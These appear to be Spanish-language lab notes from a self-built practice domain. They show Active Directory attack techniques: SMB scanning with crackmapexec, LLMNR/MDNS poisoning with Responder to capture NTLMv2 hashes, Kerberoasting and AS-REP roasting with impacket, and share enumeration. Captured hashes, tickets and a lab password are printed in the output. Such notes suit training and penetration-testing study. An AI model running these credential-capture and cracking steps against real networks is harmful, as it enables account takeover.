Con la herramienta crackmapexec podemos escanear una red por protocolo:
### ```crackmapexec smb 192.168.19.0/24:```

┌──(root㉿kali)-[/home/kali]
└─# crackmapexec smb 192.168.19.0/24                                         
SMB         192.168.19.1    445    BK               [*] Windows 11 / Server 2025 Build 26100 x64 (name:BK) (domain:bk) (signing:True) (SMBv1:False)
SMB         192.168.19.136  445    CLIENTE1         [*] Windows 10 / Server 2019 Build 19041 x64 (name:CLIENTE1) (domain:emacorp.local) (signing:False) (SMBv1:False)
SMB         192.168.19.135  445    PC-BK            [*] Windows 10 / Server 2019 Build 19041 x64 (name:PC-BK) (domain:emacorp.local) (signing:False) (SMBv1:False)
SMB         192.168.19.134  445    DC-EMACORP       [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC-EMACORP) (domain:emacorp.local) (signing:True) (SMBv1:False)

Con esto estamos enumerando la red del DNS.
La firma del bloque de mensajes del servidor (SMB) es una característica de seguridad que usa la clave de sesión y el conjunto de cifrado para agregar una firma a un mensaje que va a través de una conexión.
(SMBv1:False)
Comenzamos a envenenar el trafico:
primero escuchamos el trafico con:

### responder -I eth0

+] Listening for events...                                                  

[*] [MDNS] Poisoned answer sent to 192.168.19.134  for name DC-EMACORP.local
[*] [LLMNR]  Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP                                                                        
[*] [MDNS] Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP.local                                                                    
[*] [LLMNR]  Poisoned answer sent to 192.168.19.134 for name DC-EMACORP
[*] [MDNS] Poisoned answer sent to 192.168.19.134  for name DC-EMACORP.local
[*] [LLMNR]  Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP                                                                        
[*] [MDNS] Poisoned answer sent to fe80::357f:9f3b:4d70:32a7 for name DC-EMACORP.local                                                                    
[*] [LLMNR]  Poisoned answer sent to 192.168.19.134 for name DC-EMACORP

SMB] NTLMv2-SSP Client   : fe80::9beb:cae0:3785:b8c8
[SMB] NTLMv2-SSP Username : EMACORP\bk
[SMB] NTLMv2-SSP Hash     : bk::EMACORP:2c865e49ba3d58ea:A90EFE7F29A8D0694448502DD4E003D7:0101000000000000003407E75342DC0107DFAC85BF9F01AF0000000002000800                                                                                                                                                                             53004C004A00460001001E00570049004E002D004F00590037004200310043005400540050004                                                                                                                                                                             600530004003400570*************************041004C000300140053004C004A0046002E004C004F0                                                                                                                                                                             0430041004C000500140053004C004A0046002E004C004F00430041004C0007000800003407E7                                                                                                                                                                             5342DC0106000400020000000800300030000000000000000000000000200000D0DC1AB920B35                                                                                                                                                                             D5C2C20B58BB30E69E1F1E353D0F43EC316362957B28DC19BBC0A001000000000000000000000                                                                                                                                                                             000000000000000900220063006900660073002F0065006D00610063006F0072002E006C006F0                                                                                                                                                                             0630061006C000000000000000000 

HASH NTLM vs NTLMV2
NTLMV2 es mas largo: y hay que usar fuerza bruta.
NTLM se puede usar como autenticación.

john -w=con  hash3.txt
 -w= wordlist file
intentamos loguearnos con las contraseñas:
crackmapexec smb 192.168.19.0/24 -u 'bk' -p 'password'
##############################################################################################################33
Kerberos port 887
KDC reparte los tickets
SPN Service Principal Name se asigna a un usuario dentro del DC para darle un ticket con su clave pass cifrada.


Creamos un SPN en el DC

Microsoft Windows [Versión 10.0.17763.3650]
(c) 2018 Microsoft Corporation. Todos los derechos reservados.

C:\Users\Administrador>setspn -a emacorp.local/bk.DC-EMACORP emacorp.local\bk
Comprobando el dominio DC=emacorp,DC=local

Registrando valores de ServicePrincipalName para CN=bk,CN=Users,DC=emacorp,DC=local
        emacorp.local/bk.DC-EMACORP
Objeto actualizado


enumramos los SPN con impacket :

└─# impacket-GetUserSPNs emacorp.local/bk:'Hypercube_9701'
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name  MemberOf  PasswordLastSet             LastLogon                   Delegation 
---------------------------  ----  --------  --------------------------  --------------------------  ----------
emacorp.local/bk.DC-EMACORP  bk              2025-10-21 04:11:59.989690  2025-10-22 02:39:43.770364             

Con la opción -request solicitamos al kdc el ticket:

└─# impacket-GetUserSPNs emacorp.local/bk:'Hypercube_9701' -request
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

ServicePrincipalName         Name  MemberOf  PasswordLastSet             LastLogon                   Delegation 
---------------------------  ----  --------  --------------------------  --------------------------  ----------
emacorp.local/bk.DC-EMACORP  bk              2025-10-21 04:11:59.989690  2025-10-22 02:39:43.770364             



[-] CCache file is not found. Skipping...
$krb5tgs$23$*bk$EMACORP.LOCAL$emacorp.local/bk*$7d36268c9f34e767f17c8abf3c849992$e3d35c9d74906e769b8838ac415086deb8f7be8bf5066474c51e68c14dd87fd048480d0d1bb03bcafbce5823dffc136e01087c454327cebca9caf317e47d1eabd0562dde30774b575e3799ec01b453907501bef7fe281693b516e4535bec68cf16c78a07c3d630fe66e0a20561f978a0694adf6c701ed6fd51dea668dbe161e129f4e05c8f40d978c694242c86fac37e113a7ccb5b631d64349744a0552209e04c3e6d6968626ff1e0d381dfd26cb97e5db729d869d006af6347f6eeeaa0604f033c37c1c79a1156d54c053431610fa85b377fc***************************************************058b23b4dd4a0c6f5db109f286214dd90d6cceed2ffbb8890a4937d0f998cee75d35c265abc167dd627d6b0e3a9632efb985ca59c1edd817c7f89309db2f30663c947920e952283f3779b3ff9e6a7eebb4555e4af978dac6aeb0a5360b9abdfaf2582c3cca2c6718ecb918e8e76446f08d48e873915a28f06e6427bf1119961a9d28208444a17146371f5fbd40d5b395c86b082597e96c877cc32b3ce9bbb23a60b13cfe9a9eb1ba1401868f9b519695f55ea925e069eae7c3f3e961e55bc3ccde26e4633f25b42cc3cc319ef91e04ab83d2a2df60f7f459c9a2aa1c1cd760578d5851d66aace1785bf60729a7de5d5737845cd96687848fce8b400e0f400c9ae3a78fb2dad846bc915eaae02981548f65e4d836813d6322a7635609cb5cbeb091a3f8b8d776193dfa4649cf80ec828ffd2698a98ca58b95f337b032c7cde75c8ed6476f27530298b0dbeef2d96d2a6d0f0176112a701402edd2231a919cf8a934fcc7d60035835da6b4fd9ee531fc8e4dce4fe050d3740e465a18571772efcb4a59c15ce05612a56007b01148e34ffb60226ed58c6879f056603ffbac94f42714d981cb07293419faacab66ef8672f309fb8f97683ef4df2fb23988f4409127b317520d3986c
#########################################################################################################################################################
AS-REP cuando un usuario no necesita contraseña para autenticarse con el dominio.
Usamos la herramienta impacket para buscar usuarios del sistema.

┌──(root㉿kali)-[/home/kali]
└─# impacket-GetNPUsers emacorp.local/ -no-pass -usersfile users                                                                                             
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[-] User bk doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$bk2@EMACORP.LOCAL:2a269c5445628fb59a0d046bb052a18e$361d2f4b7a6fe399d5772859bcf7daa273829bd466b9bf6bd342466969afabfe0f472bd927cf05673fa26d7c9a8d6f6e0c413404a6b819d81f98564efc1f1627c9b55312cd21f70daad31d56b38a5ae42a3baec9ef463508cd2888cd17a5b475926644592335a0a87a269a7c2c8264b99a3d8ce9b0b2ae9d325a2624b750a0fa4f44738a1d22030710bfbf6ed81e1b0c3fd251ff074b48884b88a32885da9f03541dd31e4f3b57492e5da28a7a0af086143d88c05592e3c0408209e15db18b656071718bdabb9c321e84fba3ec64879680d7b2bf2172b39d5b07f0dcbafd7399d9a5521ce3c86fffbfd395ae69cb
##################################################################################################################################################################################################################################################################################################################

Abusando de SMB mal configurado
Podemos acceder a por smb  para listar su configuracion
smbclient //192.168.19.134/bk -U 'bk' --password=
mbclient -L  //192.168.19.134/bk/ -U 'bk' --password='Hypercube_9701'

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Admin remota
        bk              Disk      
        C$              Disk      Recurso predeterminado
        IPC$            IPC       IPC remota
        NETLOGON        Disk      Recurso compartido del servidor de inicio de sesión 
        SYSVOL          Disk      Recurso compartido del servidor de inicio de sesión 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 192.168.19.134 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available


smbmap -H 192.168.19.134 -u 'bk' -p 'pass' 

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 1 authenticated session(s)
                                                                                                                             
[+] IP: 192.168.19.134:445      Name: emacorp.local             Status: Authenticated
        Disk                                                    Permissions     Comment
        ----                                                    -----------     -------
        ADMIN$                                                  NO ACCESS       Admin remota
        bk                                                      READ, WRITE
        C$                                                      NO ACCESS       Recurso predeterminado
        IPC$                                                    READ ONLY       IPC remota
        NETLOGON                                                READ ONLY       Recurso compartido del servidor de inicio de sesión 
        SYSVOL                                                  READ ONLY       Recurso compartido del servidor de inicio de sesión 
[*] Closed 1 connections                                                                        

